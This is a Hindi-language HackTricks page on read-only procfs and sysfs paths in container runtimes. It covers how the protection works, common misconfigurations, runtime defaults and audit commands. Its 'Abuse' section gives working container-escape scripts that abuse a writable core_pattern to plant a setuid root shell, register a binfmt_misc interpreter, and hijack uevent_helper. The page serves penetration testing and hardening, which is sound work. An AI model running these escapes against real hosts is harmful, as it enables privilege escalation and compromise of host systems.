# केवल-पठन सिस्टम पाथ

{{#include ../../../../banners/hacktricks-training.md}}

केवल-पठन सिस्टम पाथ, masked paths से अलग protection हैं। किसी path को पूरी तरह छिपाने के बजाय, runtime उसे उपलब्ध कराता है, लेकिन read-only के रूप में mount करता है। यह चुने हुए procfs और sysfs locations के लिए सामान्य है, जहाँ read access स्वीकार्य या संचालन के लिए आवश्यक हो सकता है, लेकिन writes बहुत खतरनाक होंगे।

इसका उद्देश्य सीधा है: कई kernel interfaces writable होने पर कहीं अधिक खतरनाक हो जाते हैं। Read-only mount सभी reconnaissance value को समाप्त नहीं करता, लेकिन यह compromised workload को उस path के माध्यम से underlying kernel-facing files को modify करने से रोकता है।

## Operation

Runtimes अक्सर proc/sys view के कुछ हिस्सों को read-only चिह्नित करते हैं। Runtime और host के आधार पर, इसमें ऐसे paths शामिल हो सकते हैं:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

वास्तविक सूची अलग हो सकती है, लेकिन model समान रहता है: जहाँ आवश्यक हो वहाँ visibility की अनुमति दें, और default रूप से mutation को रोकें।<sup>[[1]](#references)</sup>

## Lab

Docker द्वारा घोषित read-only path list का निरीक्षण करें:
```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```
container के अंदर से mounted proc/sys view का निरीक्षण करें:
```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```
## Security Impact

Read-only system paths host पर प्रभाव डालने वाले abuse के एक बड़े वर्ग को सीमित करते हैं। भले ही attacker procfs या sysfs का निरीक्षण कर सके, वहां write न कर पाना kernel tunables, crash handlers, module-loading helpers या अन्य control interfaces से जुड़े कई प्रत्यक्ष modification paths को हटा देता है। Exposure समाप्त नहीं होता, लेकिन information disclosure से host influence तक पहुंचना कठिन हो जाता है।

## Misconfigurations

मुख्य गलतियां sensitive paths को unmask करना या read-write के रूप में remount करना, writable bind mounts के माध्यम से host proc/sys content को सीधे expose करना, या privileged modes का उपयोग करना हैं, जो प्रभावी रूप से अधिक सुरक्षित runtime defaults को bypass कर देते हैं। Kubernetes में, `procMount: Unmasked` और privileged workloads अक्सर कमजोर proc protection के साथ दिखाई देते हैं।<sup>[[2]](#references)</sup> एक अन्य सामान्य operational mistake यह मान लेना है कि runtime आमतौर पर इन paths को read-only mount करता है, इसलिए सभी workloads अभी भी उस default को inherit कर रहे हैं।

## Abuse

यदि protection कमजोर है, तो writable proc/sys entries ढूंढने से शुरुआत करें:
```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```
जब writable entries मौजूद हों, तो high-value follow-up paths में शामिल हैं:
```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```
ये commands क्या प्रकट कर सकते हैं:

- `/proc/sys` के अंतर्गत Writable entries का अक्सर अर्थ होता है कि container केवल host kernel behavior को inspect नहीं कर सकता, बल्कि उसे modify भी कर सकता है।
- `core_pattern` विशेष रूप से महत्वपूर्ण है, क्योंकि किसी Writable host-facing value को pipe handler सेट करने के बाद किसी process को crash कराकर host code-execution path में बदला जा सकता है।
- `modprobe` module-loading से संबंधित flows के लिए kernel द्वारा उपयोग किए जाने वाले helper को प्रकट करता है; Writable होने पर यह एक classic high-value target होता है।
- `binfmt_misc` बताता है कि custom interpreter registration संभव है या नहीं। यदि registration Writable है, तो यह केवल information leak के बजाय execution primitive बन सकता है।
- `panic_on_oom` host-wide kernel decision को नियंत्रित करता है और इस प्रकार resource exhaustion को host denial of service में बदल सकता है।
- `uevent_helper` Writable sysfs helper path द्वारा host-context execution उत्पन्न करने के सबसे स्पष्ट उदाहरणों में से एक है।

Interesting findings में Writable host-facing proc knobs या sysfs entries शामिल हैं, जिन्हें सामान्यतः read-only होना चाहिए। उस स्थिति में workload एक constrained container view से आगे बढ़कर kernel influence के meaningful स्तर तक पहुंच चुका होता है।

### पूर्ण उदाहरण: `core_pattern` Host Escape

यदि `/proc/sys/kernel/core_pattern` container के अंदर से Writable है और host kernel view की ओर संकेत करता है, तो crash के बाद payload execute कराने के लिए इसका दुरुपयोग किया जा सकता है:
```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
char buf[1];
for (int i = 0; i < 100; i++) buf[i] = 1;
return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```
यदि path वास्तव में host kernel तक पहुँचता है, तो payload host पर चलता है और पीछे एक setuid shell छोड़ देता है।

### पूर्ण उदाहरण: `binfmt_misc` Registration

यदि `/proc/sys/fs/binfmt_misc/register` writable है, तो matching file को execute किए जाने पर custom interpreter registration code execution उत्पन्न कर सकता है:
```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```
Host-facing writable `binfmt_misc` पर, परिणाम kernel-triggered interpreter path में code execution होता है।

### पूर्ण उदाहरण: `uevent_helper`

यदि `/sys/kernel/uevent_helper` writable है, तो matching event trigger होने पर kernel किसी host-path helper को invoke कर सकता है:
```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```
इसके इतना खतरनाक होने का कारण यह है कि helper path को सुरक्षित केवल-container context के बजाय host filesystem perspective से resolve किया जाता है।

## Checks

ये checks निर्धारित करते हैं कि जहाँ अपेक्षित हो वहाँ procfs/sysfs exposure read-only है या नहीं, और क्या workload अभी भी संवेदनशील kernel interfaces को modify कर सकता है।
```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```
यहां क्या महत्वपूर्ण है:

- एक सामान्य hardened workload में बहुत कम writable proc/sys entries होनी चाहिए।
- Writable `/proc/sys` paths अक्सर सामान्य read access की तुलना में अधिक महत्वपूर्ण होते हैं।
- यदि runtime किसी path को read-only बताता है, लेकिन वह व्यवहार में writable है, तो mount propagation, bind mounts और privilege settings की सावधानीपूर्वक समीक्षा करें।

## Runtime Defaults

| Runtime / platform | Default state | Default behavior | Common manual weakening |
| --- | --- | --- | --- |
| Docker Engine | Enabled by default | Docker संवेदनशील proc entries के लिए एक default read-only path list निर्धारित करता है | host proc/sys mounts को expose करना, `--privileged` |
| Podman | Enabled by default | Podman default read-only paths लागू करता है, जब तक उन्हें स्पष्ट रूप से relaxed न किया जाए | `--security-opt unmask=ALL`, broad host mounts, `--privileged` |
| Kubernetes | Inherits runtime defaults | Pod settings या host mounts द्वारा कमजोर किए जाने तक underlying runtime read-only path model का उपयोग करता है | `procMount: Unmasked`, privileged workloads, writable host proc/sys mounts |
| containerd / CRI-O under Kubernetes | Runtime default | आमतौर पर OCI/runtime defaults पर निर्भर करता है | Kubernetes row जैसा ही; direct runtime config changes behavior को कमजोर कर सकते हैं |

मुख्य बात यह है कि read-only system paths आमतौर पर runtime default के रूप में मौजूद होते हैं, लेकिन privileged modes या host bind mounts के जरिए इन्हें आसानी से कमजोर किया जा सकता है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [OCI Runtime Specification: Linux Container Configuration (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API Reference: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
